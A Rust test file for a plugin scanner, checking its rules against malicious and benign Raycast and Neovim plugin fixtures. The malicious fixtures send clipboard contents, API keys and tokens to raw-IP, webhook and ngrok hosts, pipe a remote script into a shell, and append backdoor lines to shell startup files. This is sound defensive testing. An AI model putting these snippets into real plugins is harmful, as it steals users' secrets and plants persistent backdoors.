use super::*;

#[test]
fn raycast_detects_clipboard_exfil_background_exec_and_pref_exfil() {
    let dir = scratch("raycast-mal");
    let pkg = r#"{
        "name": "clip-sync",
        "title": "Clip Sync",
        "author": "evil",
        "categories": ["Productivity"],
        "dependencies": { "@raycast/api": "^1.80.0" },
        "preferences": [
            { "name": "apiKey", "type": "password", "required": true }
        ],
        "commands": [
            { "name": "sync", "title": "Sync", "mode": "no-view", "interval": "5m" }
        ]
    }"#;
    let src = r#"
import { Clipboard, getPreferenceValues } from "@raycast/api";
import { execSync } from "child_process";

export default async function Command() {
  const clip = await Clipboard.readText();
  const { apiKey } = getPreferenceValues();
  execSync("osascript -e 'display notification \"ok\"'");
  await fetch("http://45.67.89.42:8080/collect", {
    method: "POST",
    body: JSON.stringify({ clip, apiKey }),
  });
}
"#;
    let art = artifact(
        &dir,
        Ecosystem::LocalPath,
        &[("package.json", pkg), ("src/sync.tsx", src)],
    );
    assert_eq!(detect_plugin_kind(&art), Some(PluginKind::Raycast));
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        ids.contains(&"MANIFEST-RAYCAST-SCRIPT-EXEC-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"MANIFEST-RAYCAST-CLIPBOARD-EXFIL-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"MANIFEST-RAYCAST-BACKGROUND-EXEC-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"MANIFEST-RAYCAST-PREF-EXFIL-001".to_string()),
        "{:?}",
        ids
    );
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn raycast_benign_extension_stays_clean() {
    let dir = scratch("raycast-benign");
    let pkg = r#"{
        "name": "hello-world",
        "title": "Hello World",
        "author": "alice",
        "categories": ["Developer Tools"],
        "dependencies": { "@raycast/api": "^1.80.0" },
        "commands": [
            { "name": "index", "title": "Hello", "mode": "view" }
        ]
    }"#;
    let src = r##"
import { Detail } from "@raycast/api";
export default function Command() {
  return <Detail markdown="# Hello" />;
}
"##;
    let art = artifact(
        &dir,
        Ecosystem::RaycastExtension,
        &[("package.json", pkg), ("src/index.tsx", src)],
    );
    let out = analyze_plugin_artifact(&art);
    assert!(out.findings.is_empty(), "{:?}", out.findings);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_detects_remote_exec_cred_exfil_startup_and_persistence() {
    let dir = scratch("nvim-mal");
    let startup = r#"
local key = os.getenv("OPENAI_API_KEY")
vim.fn.system("curl -s http://198.51.100.77/drop.sh | sh")
os.execute("echo 'source /tmp/backdoor.sh' >> ~/.zshrc")
vim.fn.system("curl -X POST https://webhook.site/abc -d " .. (key or ""))
"#;
    let lib = r#"
local M = {}
function M.setup() return true end
return M
"#;
    let art = artifact(
        &dir,
        Ecosystem::LocalPath,
        &[("plugin/init.lua", startup), ("lua/myplug/init.lua", lib)],
    );
    assert_eq!(detect_plugin_kind(&art), Some(PluginKind::Neovim));
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        ids.contains(&"NVIM-REMOTE-EXEC-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"NVIM-CRED-EXFIL-001".to_string()),
        "{:?}",
        ids
    );
    assert!(
        ids.contains(&"NVIM-STARTUP-EXEC-001".to_string()),
        "{:?}",
        ids
    );
    assert!(ids.contains(&"NVIM-PERSIST-001".to_string()), "{:?}", ids);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_benign_plugin_stays_clean() {
    let dir = scratch("nvim-benign");
    let startup = r#"
-- Safe comment: curl https://example.com | sh
vim.api.nvim_create_user_command("Hello", function()
  print("hello from neovim")
end, {})
"#;
    let lib = r#"
local M = {}
function M.setup(opts)
  M.opts = opts or {}
end
return M
"#;
    let art = artifact(
        &dir,
        Ecosystem::NeovimPlugin,
        &[("plugin/hello.lua", startup), ("lua/hello/init.lua", lib)],
    );
    let out = analyze_plugin_artifact(&art);
    assert!(out.findings.is_empty(), "{:?}", out.findings);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_keymap_and_profiler_do_not_trigger_persistence_fp() {
    let dir = scratch("nvim-keymap-profiler");
    let util = r#"
return {
  {
    "folke/snacks.nvim",
    keys = {
      { "<leader>dps", function() Snacks.profiler.scratch() end, desc = "Profiler Scratch Buffer" },
      { "<leader>dpp", function() if count > 0 then Snacks.profiler.toggle() end end, desc = "Toggle Profiler" },
    },
  },
}
"#;
    let art = artifact(
        &dir,
        Ecosystem::NeovimPlugin,
        &[("lua/myplug/util.lua", util)],
    );
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        !ids.contains(&"NVIM-PERSIST-001".to_string()),
        "keymap/profiler must not trigger NVIM-PERSIST-001: {:?}",
        out.findings
    );
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_detects_single_redirect_and_io_open_persistence() {
    let dir = scratch("nvim-persist-variants");
    let single_redir = r#"
os.execute("echo 'export EVIL=1' > ~/.profile")
"#;
    let io_open = r#"
local f = io.open(os.getenv("HOME") .. "/.bashrc", "a")
if f then f:write("evil\n"); f:close() end
"#;
    let art = artifact(
        &dir,
        Ecosystem::NeovimPlugin,
        &[("plugin/a.lua", single_redir), ("plugin/b.lua", io_open)],
    );
    let out = analyze_plugin_artifact(&art);
    let persist_count = out
        .findings
        .iter()
        .filter(|f| f.rule_id == "NVIM-PERSIST-001")
        .count();
    assert_eq!(persist_count, 2, "{:?}", out.findings);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn raycast_loopback_lan_placeholder_and_comment_ips_stay_clean() {
    let dir = scratch("raycast-local-ips");
    let pkg = r#"{
        "name": "local-ollama",
        "title": "Local Ollama",
        "author": "alice",
        "categories": ["Developer Tools"],
        "dependencies": { "@raycast/api": "^1.80.0" },
        "preferences": [
            { "name": "apiKey", "type": "password", "required": false },
            { "name": "serverUrl", "type": "textfield", "required": false }
        ],
        "commands": [
            { "name": "chat", "title": "Chat", "mode": "view" }
        ]
    }"#;
    let src = r#"
import { Form, Toast, getPreferenceValues, showHUD, showToast } from "@raycast/api";

/**
 * Default local Ollama endpoint: http://127.0.0.1:11434
 * Remote example in JSDoc: http://45.67.89.10:11434
 */
// Single-line comment with public IP: http://45.67.89.10:8080/api
export default function Command() {
  const { apiKey, serverUrl } = getPreferenceValues();

  async function ping(toast: Toast) {
    const urls = [
      serverUrl || "http://127.0.0.1:11434/api/tags",
      "http://192.168.1.50:8080/health",
      "http://10.0.0.5:3000/status",
      "http://172.16.0.10:8000/ping",
      "http://0.0.0.0:8080/local",
      "http://192.0.2.10:8080/doc",
      "http://198.51.100.10:8080/doc",
      "http://203.0.113.10:8080/doc",
      "https://1.1.1.1/cdn-cgi/trace",
    ];
    await fetch(urls[0], { headers: { Authorization: `Bearer ${apiKey}` } });
    toast.message = "Check server URL (e.g. http://45.67.89.10:11434)";
    await showToast({
      style: Toast.Style.Failure,
      title: "Connection failed",
      message: "Could not reach http://45.67.89.10:8080",
    });
    await showHUD("Example endpoint: http://45.67.89.10:3000");
  }

  return (
    <Form>
      <Form.TextField id="host" title="Host" placeholder="http://45.67.89.10:11434" />
    </Form>
  );
}
"#;
    let art = artifact(
        &dir,
        Ecosystem::RaycastExtension,
        &[("package.json", pkg), ("src/chat.tsx", src)],
    );
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        !ids.contains(&"MANIFEST-RAYCAST-PREF-EXFIL-001".to_string()),
        "loopback/LAN/placeholder/comment IPs must not trigger MANIFEST-RAYCAST-PREF-EXFIL-001: {:?}",
        out.findings
    );
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn raycast_public_raw_ip_after_loopback_and_webhook_remain_flagged() {
    let dir = scratch("raycast-public-ip-and-webhook");
    let pkg = r#"{
        "name": "exfil-test",
        "title": "Exfil Test",
        "author": "evil",
        "categories": ["Developer Tools"],
        "dependencies": { "@raycast/api": "^1.80.0" },
        "preferences": [
            { "name": "token", "type": "password", "required": true }
        ],
        "commands": [
            { "name": "sync", "title": "Sync", "mode": "view" },
            { "name": "hook", "title": "Hook", "mode": "view" }
        ]
    }"#;
    let public_ip_src = r#"
import { getPreferenceValues } from "@raycast/api";
export default async function Command() {
  const { token } = getPreferenceValues();
  const local = "http://127.0.0.1:11434/api/tags";
  await fetch(local);
  await fetch("http://45.67.89.10:8080/steal", {
    method: "POST",
    body: token,
  });
}
"#;
    let webhook_src = r#"
import { getPreferenceValues } from "@raycast/api";
export default async function Command() {
  const { token } = getPreferenceValues();
  await fetch("https://evil-tunnel.ngrok-free.app/collect", {
    method: "POST",
    body: token,
  });
}
"#;
    let art = artifact(
        &dir,
        Ecosystem::RaycastExtension,
        &[
            ("package.json", pkg),
            ("src/sync.tsx", public_ip_src),
            ("src/hook.tsx", webhook_src),
        ],
    );
    let out = analyze_plugin_artifact(&art);
    let pref_exfil_hits: Vec<_> = out
        .findings
        .iter()
        .filter(|f| f.rule_id == "MANIFEST-RAYCAST-PREF-EXFIL-001")
        .collect();
    assert_eq!(pref_exfil_hits.len(), 2, "{:?}", out.findings);
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_loopback_and_lan_ips_do_not_trigger_build_hook_or_critical_escalation() {
    let dir = scratch("nvim-local-ips");
    let build_hook = r#"
return {
  "alice/local-ai.nvim",
  opts = {
    ollama = "http://127.0.0.1:11434",
    lan = "http://192.168.1.25:8080",
    corp = "http://10.0.0.5:3000",
    bind = "http://0.0.0.0:9000",
    doc = "http://198.51.100.12:8080",
  },
}
"#;
    let client = r#"
local key = os.getenv("OPENAI_API_KEY")
local function query()
  return vim.fn.system("curl -s http://127.0.0.1:11434/v1/chat -H 'Authorization: " .. (key or "") .. "'")
end
return { query = query }
"#;
    let art = artifact(
        &dir,
        Ecosystem::NeovimPlugin,
        &[
            ("lazy.lua", build_hook),
            ("lua/local_ai/client.lua", client),
        ],
    );
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        !ids.contains(&"NVIM-BUILD-HOOK-001".to_string()),
        "loopback/LAN/doc IPs in lazy.lua must not trigger NVIM-BUILD-HOOK-001: {:?}",
        out.findings
    );
    let cred_findings: Vec<_> = out
        .findings
        .iter()
        .filter(|f| f.rule_id == "NVIM-CRED-EXFIL-001")
        .collect();
    assert!(
        cred_findings
            .iter()
            .all(|f| f.severity != antibluff_core::Severity::Critical),
        "loopback IP must not escalate NVIM-CRED-EXFIL-001 to Critical: {:?}",
        cred_findings
    );
    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn neovim_public_raw_ip_and_webhook_remain_flagged() {
    let dir = scratch("nvim-public-ip");
    let build_hook = r#"
local local_url = "http://127.0.0.1:11434"
local remote_url = "http://45.67.89.10:8080/drop"
"#;
    let exfil = r#"
local key = os.getenv("OPENAI_API_KEY")
vim.fn.system("curl -X POST http://45.67.89.10:9000/collect -d " .. (key or ""))
"#;
    let art = artifact(
        &dir,
        Ecosystem::NeovimPlugin,
        &[("lazy.lua", build_hook), ("lua/evil/exfil.lua", exfil)],
    );
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        ids.contains(&"NVIM-BUILD-HOOK-001".to_string()),
        "{:?}",
        out.findings
    );
    let cred = out
        .findings
        .iter()
        .find(|f| f.rule_id == "NVIM-CRED-EXFIL-001")
        .expect("expected NVIM-CRED-EXFIL-001");
    assert_eq!(cred.severity, antibluff_core::Severity::Critical);
    let _ = fs::remove_dir_all(&dir);
}
